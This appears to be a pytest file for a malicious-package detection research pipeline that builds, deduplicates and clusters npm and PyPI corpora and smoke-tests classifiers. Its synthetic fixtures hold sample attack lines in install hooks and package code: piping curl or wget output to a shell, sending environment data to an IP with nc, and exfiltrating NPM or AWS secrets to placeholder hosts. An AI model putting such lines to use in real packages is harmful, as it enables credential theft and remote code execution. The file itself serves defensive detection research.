"""Unit and integration tests for Paper 5R Stage 2 fetch, corpus freeze, and CPU diagnostics."""

from __future__ import annotations

import csv
import importlib.util
import io
import json
import sys
import tarfile
import time
import zipfile
from pathlib import Path

import numpy as np
import pyarrow as pa
import pyarrow.parquet as pq

SCRIPTS_DIR = Path(__file__).resolve().parents[1] / "scripts"
sys.path.insert(0, str(SCRIPTS_DIR))


def _load_script(name: str):
    path = SCRIPTS_DIR / f"{name}.py"
    spec = importlib.util.spec_from_file_location(name, path)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


freeze_mod = _load_script("freeze_capflow_corpus")
fetch_mod = _load_script("fetch_benign_corpora")
diag_mod = _load_script("cpu_prepilot_diagnostic")
pilot_mod = _load_script("train_capflow_pilot")

from capflow_ssc.tac_graph import (
    PackageSnapshot,
    cluster_type3_packages,
    compute_type3_ast_signature,
)


def _make_tgz_bytes(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for path, txt in files.items():
            raw = txt.encode("utf-8")
            ti = tarfile.TarInfo(name=path)
            ti.size = len(raw)
            tf.addfile(ti, io.BytesIO(raw))
    return buf.getvalue()


def _make_zip_bytes(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for path, txt in files.items():
            zf.writestr(path, txt)
    return buf.getvalue()


def test_parse_benign_list_line_and_omc_date_stripping() -> None:
    assert freeze_mod.pkg_name_from_archive_filename("2022-11-08-bloxflipscraper.zip", "pypi") == "bloxflipscraper"
    assert freeze_mod.pkg_name_from_archive_filename("2023-01-12-foo_bar-1.0.2.tar.gz", "pypi") == "foo-bar"
    assert fetch_mod.parse_benign_list_line(
        "@0xelod@smart-order-router/3.25.4-theta/@0xelod@smart-order-router-3.25.4-theta.tgz"
    ) == ("@0xelod/smart-order-router", "3.25.4-theta")
    assert fetch_mod.parse_benign_list_line("10print/2.0.0/10print-2.0.0.tgz") == ("10print", "2.0.0")
    assert fetch_mod.parse_benign_list_line("@ozon-fe##media-player/90.19.0/media.tgz") == (
        "@ozon-fe/media-player",
        "90.19.0",
    )
    assert fetch_mod.parse_benign_list_line("@scope/my-pkg@1.2.3") == ("@scope/my-pkg", "1.2.3")
    assert fetch_mod.parse_benign_list_line("simple-pkg@0.4.1") == ("simple-pkg", "0.4.1")
    assert fetch_mod.parse_benign_list_line("bare-pkg") == ("bare-pkg", None)
    assert fetch_mod.has_install_hook({"postinstall": "node install.js"}) is True
    assert fetch_mod.has_install_hook({"test": "jest", "postinstall": "  "}) is False


def test_load_snapshot_from_bytes_security_and_stripping() -> None:
    malicious_path_zip = _make_zip_bytes(
        {
            "__MACOSX/package/._index.js": "garbage",
            "package/node_modules/evil/index.js": "eval('skip')",
            "../outside.js": "console.log('traverse')",
            "package/huge.js": "x" * 300_000,
            "package/package.json": json.dumps(
                {
                    "name": "@acme/tool",
                    "version": "1.0.0",
                    "repository": {"url": "https://github.com/AcmeOrg/tool.git"},
                    "scripts": {"postinstall": "node index.js"},
                }
            ),
            "package/index.js": (
                "const u = 'https://api.example.invalid/collect';\n"
                "const p = process.env.SECRET_KEY || 'fallback_padding_to_exceed_64_bytes';\n"
            ),
        }
    )
    res = freeze_mod.load_snapshot_from_bytes(malicious_path_zip, "acme-tool@1.0.0.zip", ecosystem="npm")
    snap: PackageSnapshot = res["snapshot"]
    assert set(snap.files.keys()) == {"package.json", "index.js"}
    assert res["package_name"] == "@acme/tool"
    assert res["maintainer_hint"] == "scope:@acme"
    assert len(res["code_file_sha256s"]) == 1


def test_lsh_cluster_equivalence_with_brute_force() -> None:
    # Two near-identical Type-3 clones (renamed identifiers + extra statement) vs 2 distinct pkgs
    c1a = PackageSnapshot(
        files={
            "a.js": (
                "const d = require('https');\n"
                "function sendA(tok) { const x = Buffer.from(tok).toString('base64'); d.request('https://a.invalid/' + x); }\n"
                "sendA(process.env.NPM_TOKEN);\n"
            )
        }
    )
    c1b = PackageSnapshot(
        files={
            "b.js": (
                "const h = require('https');\n"
                "function postB(k) { const y = Buffer.from(k).toString('base64'); h.request('https://b.invalid/' + y); }\n"
                "postB(process.env.NPM_TOKEN);\n"
            )
        }
    )
    d2 = PackageSnapshot(
        files={
            "setup.py": "import os\nfor idx in range(5):\n    print(idx * 2 + 1)\n"
        }
    )
    d3 = PackageSnapshot(
        files={
            "package.json": '{"scripts":{"preinstall":"curl https://c.invalid | sh"}}'
        }
    )
    pkgs = [c1a, c1b, d2, d3]
    brute = cluster_type3_packages(pkgs, threshold=0.70)
    sigs = [compute_type3_ast_signature(p)[1] for p in pkgs]
    lsh = freeze_mod.lsh_cluster_signatures(sigs, threshold=0.70, prefix="t")

    assert len(set(brute)) == len(set(lsh))
    assert (brute[0] == brute[1]) == (lsh[0] == lsh[1])
    assert lsh[0] != lsh[2] and lsh[0] != lsh[3] and lsh[2] != lsh[3]


def test_end_to_end_freeze_purge_monorepo_and_cpu_diagnostic(tmp_path: Path) -> None:
    raw_dir = tmp_path / "raw_cache"
    omc_dir = raw_dir / "omcbench"
    (omc_dir / "packages").mkdir(parents=True)
    (omc_dir / "results").mkdir(parents=True)
    (omc_dir / "data").mkdir(parents=True)

    # 1. Build 2 OMCBench packages (1 JS mal, 1 Py benign) with file_labels.parquet
    omc_mal_code = (
        "const tok = process.env.AWS_SECRET_ACCESS_KEY;\n"
        "https.request('https://omc-exfil.invalid/drop', tok + '_long_padding_for_sha256_check');\n"
    )
    omc_ben_code = "def add(x, y):\n    return x + y + len('benign_padding_for_sha256_validation_123456')\n"
    omc_mal_bytes = _make_zip_bytes(
        {
            "package/package.json": '{"name": "omc-evil-pkg", "scripts": {"preinstall": "node index.js"}}',
            "package/index.js": omc_mal_code,
        }
    )
    omc_ben_bytes = _make_tgz_bytes(
        {
            "omc_good-1.0/omc_good/__init__.py": omc_ben_code,
        }
    )
    (omc_dir / "packages" / "omc-evil-pkg@1.0.0.zip").write_bytes(omc_mal_bytes)
    (omc_dir / "packages" / "omc_good-1.0.tar.gz").write_bytes(omc_ben_bytes)

    with (omc_dir / "results" / "manifest.csv").open("w", encoding="utf-8", newline="") as fh:
        w = csv.writer(fh)
        w.writerow(["folder_name", "ecosystem", "label_true"])
        w.writerow(["omc-evil-pkg@1.0.0.zip", "js", "malicious"])
        w.writerow(["omc_good-1.0.tar.gz", "py", "benign"])

    import hashlib

    pq_tbl = pa.table(
        {
            "project_name": ["omc-evil-pkg@1.0.0.zip", "omc_good-1.0.tar.gz"],
            "ecosystem": ["js", "py"],
            "filename": ["index.js", "omc_good/__init__.py"],
            "file_sha256": [
                hashlib.sha256(omc_mal_code.encode()).hexdigest(),
                hashlib.sha256(omc_ben_code.encode()).hexdigest(),
            ],
            "file_label": ["malicious", "benign"],
        }
    )
    pq.write_table(pq_tbl, omc_dir / "data" / "file_labels.parquet")

    # 2. Build NPMStudy.zip with: 1 same-name leak, 1 SHA-256 leak, 1 stub, 6 diverse clean mal pkgs
    (raw_dir / "figshare_31869370").mkdir(parents=True)
    npm_zip_path = raw_dir / "figshare_31869370" / "66774704_NPMStudy.zip"
    with zipfile.ZipFile(npm_zip_path, "w") as zf:
        zf.writestr(
            "NPMStudy/Dataset/zip_malware/omc-evil-pkg/99.0.0/omc-evil-pkg-99.0.0.tgz",
            _make_tgz_bytes({"package/index.js": "https.request('https://name-leak.invalid/drop', process.env.SECRET);"}),
        )
        zf.writestr(
            "NPMStudy/Dataset/zip_malware/different-name-sha-leak/1.0.0/different-name-sha-leak-1.0.0.tgz",
            _make_tgz_bytes({"package/src/steal.js": omc_mal_code}),
        )
        zf.writestr(
            "NPMStudy/Dataset/zip_malware/empty-stub-pkg/1.0.0/empty-stub-pkg-1.0.0.tgz",
            _make_tgz_bytes({"package/README.md": "empty placeholder"}),
        )
        zf.writestr(
            "NPMStudy/Dataset/zip_malware/zero-signal-takedown/1.0.0/zero-signal-takedown-1.0.0.tgz",
            _make_tgz_bytes(
                {
                    "package/package.json": '{"name": "zero-signal-takedown", "version": "1.0.0"}',
                    "package/index.js": "module.exports = {};\n",
                }
            ),
        )
        mal_js_variants = [
            "const a=1; const s=process.env.S; https.request('https://e0.invalid/'+a, s);",
            "eval(Buffer.from('cGF5bG9hZF8xX2xvbmdfc3RyaW5nXzEyMzQ1', 'base64').toString());",
            "const fn=(k)=>{ if(k){ return process.env.KEY; } return ''; }; require('child_process').execSync('id');",
            "try{ eval(atob('ZGF0YV8zX29iZg==')); }catch(e){ console.log(e); }",
            "class X{ run(){ return require('fs').writeFileSync('/tmp/a', process.env.P||'x'); } } new X().run();",
            "for(let i=0;i<2;i++){ require('https').get('https://e5.invalid/?i='+i); }",
        ]
        bash_cmds = [
            "curl https://b0.invalid/s | sh",
            "wget -qO- https://b1.invalid/p | bash",
            "whoami && env | nc 192.0.2.1 4444",
        ]
        for i in range(6):
            use_bash = i in (0, 2, 4)
            files = {
                "package/package.json": json.dumps(
                    {
                        "name": f"mal-clean-{i}",
                        "scripts": {"preinstall": bash_cmds[i // 2]}
                        if use_bash
                        else {"postinstall": "node run.js"},
                    }
                )
            }
            if not use_bash:
                files["package/run.js"] = mal_js_variants[i]
            zf.writestr(
                f"NPMStudy/Dataset/zip_malware/mal-clean-{i}/1.0.0/mal-clean-{i}-1.0.0.tgz",
                _make_tgz_bytes(files),
            )

    # 3. Build Zenodo 20814365 malicious_2134.tar.gz (5 diverse PyPI malicious pkgs)
    py_mal_variants = [
        "import os, urllib.request\nurllib.request.urlopen('https://py0.invalid', data=os.environ.get('T','').encode())\n",
        "import subprocess\nsubprocess.run(['sh', '-c', 'whoami'])\n",
        "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n",
        "with open('/tmp/p', 'w') as fh:\n    fh.write('drop')\n",
        "import socket\ns=socket.socket()\ns.connect(('198.51.100.2', 8080))\n",
    ]
    (raw_dir / "zenodo_20814365").mkdir(parents=True)
    with tarfile.open(raw_dir / "zenodo_20814365" / "malicious_2134.tar.gz", "w:gz") as outer:
        for i, body in enumerate(py_mal_variants):
            inner = _make_tgz_bytes({f"pymal_{i}-1.0/setup.py": body})
            ti = tarfile.TarInfo(name=f"malicious_2134/pymal_{i}-1.0.tar.gz")
            ti.size = len(inner)
            outer.addfile(ti, io.BytesIO(inner))

    # 4. Benign corpora (npm general + hooks with same @monorepo pair + diverse other ASTs + pypi)
    (raw_dir / "benign_npm" / "general").mkdir(parents=True)
    (raw_dir / "benign_npm" / "hooks").mkdir(parents=True)
    (raw_dir / "benign_pypi").mkdir(parents=True)
    ben_js_variants = [
        "exports.fn = (a, b) => a + b;\n",
        "function clamp(v, lo, hi){ if(v < lo) return lo; return v > hi ? hi : v; } module.exports = clamp;\n",
        "class Bag{ constructor(){ this.arr=[]; } push(x){ this.arr.push(x); } } module.exports=Bag;\n",
        "const MAP = {a: 1, b: 2, c: 3}; exports.get = (k) => MAP[k] || 0;\n",
        "async function waitTick(){ return Promise.resolve(42); } exports.waitTick = waitTick;\n",
        "for(let n of [1,2,3]){ if(n===2) break; }\n",
    ]
    for i, js_body in enumerate(ben_js_variants):
        (raw_dir / "benign_npm" / "general" / f"gen_{i}.tgz").write_bytes(
            _make_tgz_bytes(
                {
                    "package/package.json": json.dumps({"name": f"ben-gen-{i}", "version": "1.0.0"}),
                    "package/index.js": js_body,
                }
            )
        )
    hook_variants = [
        "const fs = require('fs'); fs.writeFileSync('dist.txt', 'ok');\n",
        "const p = require('path'); console.log(p.join('a', 'b'));\n",
        "if (process.platform === 'linux') { console.log('linux build'); } else { console.log('other'); }\n",
        "try { require('fs').mkdirSync('build', {recursive: true}); } catch (e) { throw e; }\n",
        "const items = [10, 20, 30].map((v) => v * 2); module.exports = items;\n",
        "class Builder { build() { return 1 + 2; } } new Builder().build();\n",
    ]
    for i, h_body in enumerate(hook_variants):
        scope = "@monorepo" if i < 2 else f"@other{i}"
        (raw_dir / "benign_npm" / "hooks" / f"hook_{i}.tgz").write_bytes(
            _make_tgz_bytes(
                {
                    "package/package.json": json.dumps(
                        {"name": f"{scope}/tool-{i}", "scripts": {"postinstall": "node build.js"}}
                    ),
                    "package/build.js": h_body,
                }
            )
        )
    bpy_variants = [
        "def calc(n):\n    return sum(range(n))\n",
        "class CounterBox:\n    def __init__(self):\n        self.v = 0\n    def inc(self):\n        self.v += 1\n",
        "def fib(k):\n    a, b = 0, 1\n    for _ in range(k):\n        a, b = b, a + b\n    return a\n",
        "try:\n    DATA = {'k': [1, 2, 3]}\nexcept KeyError:\n    DATA = {}\n",
        "items = [x * x for x in range(8) if x % 2 == 0]\n",
    ]
    for i, py_body in enumerate(bpy_variants):
        (raw_dir / "benign_pypi" / f"bpy_{i}.tar.gz").write_bytes(
            _make_tgz_bytes({f"bpy_{i}-1.0/pkg/core.py": py_body})
        )

    out_dir = tmp_path / "processed"
    summary_p = tmp_path / "summary.json"
    diag_p = tmp_path / "diag.json"

    old_argv = sys.argv
    try:
        sys.argv = [
            "freeze_capflow_corpus.py",
            "--raw-dir",
            str(raw_dir),
            "--out-dir",
            str(out_dir),
            "--summary-json",
            str(summary_p),
            "--workers",
            "1",
            "--seed",
            "42",
        ]
        freeze_mod.main()

        summary = json.loads(summary_p.read_text(encoding="utf-8"))
        assert summary["contract_version"] == "v1.3"
        assert summary["omcbench_zero_overlap_verified"] is True
        assert summary["fold_cluster_disjoint_verified"] is True
        assert summary["omcbench_stats"]["file_labels_matched_parquet"] == 2
        assert summary["raw_and_purge_counts"]["empty_stubs_dropped_by_source"]["npmstudy_malware"] == 2
        assert summary["raw_and_purge_counts"]["zero_evidence_mal_stubs_dropped_by_source"]["npmstudy_malware"] == 1
        assert summary["raw_and_purge_counts"]["omcbench_purged_by_key"]["package_name"] >= 1
        assert summary["raw_and_purge_counts"]["omcbench_purged_by_key"]["code_file_sha256"] >= 1
        assert summary["clean_corpus_stats"]["pypi_mal_trigger_hook_pct"] == 100.0
        assert summary["clean_corpus_stats"]["benign_val_files_count"] >= 10
        assert summary["clean_corpus_stats"]["benign_val_files_by_source"].get("benign_npm_hooks", 0) == 0

        frozen_rows = diag_mod.load_jsonl_gz(out_dir / "capflow_v13_frozen.jsonl.gz")
        omc_frozen_rows = diag_mod.load_jsonl_gz(out_dir / "omcbench_frozen.jsonl.gz")
        ben_val_path = out_dir / "benign_val_files_v13.jsonl.gz"
        assert ben_val_path.exists()
        bval_rows = diag_mod.load_jsonl_gz(ben_val_path)
        assert all(str(bf["source"]) in {"benign_npm_general", "benign_pypi"} for bf in bval_rows)
        assert all(int(bf["tac_file_idx"]) >= 0 for bf in bval_rows)
        assert all(len(r["tac_graph"]["node_file_idx"]) == len(r["tac_graph"]["node_types"]) for r in frozen_rows)
        assert all(
            len(r["tac_graph"]["node_file_idx"]) == len(r["tac_graph"]["node_types"])
            and all(int(fr["tac_file_idx"]) >= 0 for fr in r["file_records"])
            for r in omc_frozen_rows
        )
        # Both @monorepo benign packages must share cluster_id and land in exact same fold
        mono_rows = [r for r in frozen_rows if r["source"] == "benign_npm_hooks"]
        assert mono_rows[0]["cluster_id"] == mono_rows[1]["cluster_id"]
        assert mono_rows[0]["fold"] == mono_rows[1]["fold"]
        assert not np.any(["package_name" in r for r in frozen_rows])

        sys.argv = [
            "cpu_prepilot_diagnostic.py",
            "--frozen-jsonl",
            str(out_dir / "capflow_v13_frozen.jsonl.gz"),
            "--omcbench-jsonl",
            str(out_dir / "omcbench_frozen.jsonl.gz"),
            "--benign-val-files-jsonl",
            str(ben_val_path),
            "--summary-json",
            str(summary_p),
            "--raw-dir",
            str(raw_dir),
            "--out-receipt",
            str(diag_p),
        ]
        diag_mod.main()
        diag = json.loads(diag_p.read_text(encoding="utf-8"))
        assert diag["contract_version"] == "v1.3"
        assert diag["independent_fold_disjoint_verified"] is True
        assert diag["metadata_version_invariance_audit"]["invariance_rate"] == 1.0
        assert "arm2_malguard_tac_bag_gbdt" in diag["baselines_5fold_val_locked"]
        assert "micro_sub3kb_le2files_stratum" in diag["baselines_5fold_val_locked"]["arm2_malguard_tac_bag_gbdt"]
        assert diag["real_batch_cpu_smoke"]["tac_param_delta_sum"] > 0.0
        assert diag["real_batch_cpu_smoke"]["molot_param_delta_sum"] > 0.0
        assert "tac_file_mil_loss" in diag["real_batch_cpu_smoke"]
        assert "tac_supcon_loss" in diag["real_batch_cpu_smoke"]
        assert "cerebro_tokens" in frozen_rows[0]

        pilot_p = tmp_path / "pilot_smoke.json"
        preds_p = tmp_path / "pilot_smoke_preds.json.gz"
        sys.argv = [
            "train_capflow_pilot.py",
            "--frozen-jsonl",
            str(out_dir / "capflow_v13_frozen.jsonl.gz"),
            "--omcbench-jsonl",
            str(out_dir / "omcbench_frozen.jsonl.gz"),
            "--benign-val-files-jsonl",
            str(ben_val_path),
            "--out-json",
            str(pilot_p),
            "--seed",
            "42",
            "--device",
            "cpu",
            "--wandb-mode",
            "disabled",
            "--cpu-smoke",
            "--save-preds-gz",
            str(preds_p),
        ]
        pilot_mod.main()
        pilot = json.loads(pilot_p.read_text(encoding="utf-8"))
        assert pilot["contract_version"] == "v1.3"
        assert pilot["independent_fold_disjoint_verified"] is True
        assert set(pilot["arms"].keys()) == set(pilot_mod.ARM_NAMES)
        assert pilot["param_parity"]["max_param_delta_pct"] < 0.05
        assert pilot["benign_val_files_loaded"] >= 1
        for arm_k in (
            "arm3_cerebro_scrubbed",
            "arm4_molot_m3_matched",
            "arm5_tac_graph_no_con",
            "arm6_capflow_ssc_full",
        ):
            assert pilot["smoke_checks"][arm_k]["loss_finite"] is True
            assert pilot["smoke_checks"][arm_k]["mean_param_delta_sum"] > 0.0
            assert "micro_sub3kb_le2files_stratum" in pilot["arms"][arm_k]
            assert "size_file_matched_stratum" in pilot["arms"][arm_k]
            assert set(pilot["arms"][arm_k]["evasion_subtypes"].keys()) == set(pilot_mod.EVASION_SUBTYPE_KEYS)
            assert pilot["arms"][arm_k]["omcbench_pkg"]["val_locked_threshold_leak_free"] is True
            assert "file_val_thresholds" in pilot["arms"][arm_k]["omcbench_file_loc"]
            assert "top1_mal_file_loc_acc" in pilot["arms"][arm_k]["omcbench_file_loc"]
        assert preds_p.exists()
        import gzip as _gzip

        preds_obj = json.loads(_gzip.decompress(preds_p.read_bytes()).decode("utf-8"))
        assert preds_obj["contract_version"] == "v1.3"
        assert set(preds_obj["val_thresholds_by_arm"].keys()) == set(pilot_mod.ARM_NAMES)
        assert set(preds_obj["file_val_thresholds_by_arm"].keys()) == set(pilot_mod.ARM_NAMES)
        assert len(preds_obj["predictions"]) == pilot["records_evaluated"]
        assert len(preds_obj["omc_pkg_predictions"]) == pilot["omcbench_pkgs_evaluated"]
        assert len(preds_obj["omc_file_predictions"]) == pilot["omcbench_files_evaluated"]
        if preds_obj["predictions"]:
            assert set(preds_obj["predictions"][0]["scores_by_arm"].keys()) == set(pilot_mod.ARM_NAMES)
    finally:
        sys.argv = old_argv


def test_lsh_cluster_large_clone_clique_speed() -> None:
    base = np.arange(100, 164, dtype=np.uint64)
    sigs = [base.copy() for _ in range(2000)]
    for k in range(1, 21):
        sigs.append(np.arange(k * 1000, k * 1000 + 64, dtype=np.uint64))

    t0 = time.monotonic()
    clusters = freeze_mod.lsh_cluster_signatures(sigs, threshold=0.70, prefix="c")
    elapsed = time.monotonic() - t0

    assert elapsed < 0.5, f"LSH large clone clique clustering too slow: {elapsed:.3f}s"
    assert len(clusters) == 2020
    assert len(set(clusters)) == 21
    assert len(set(clusters[:2000])) == 1
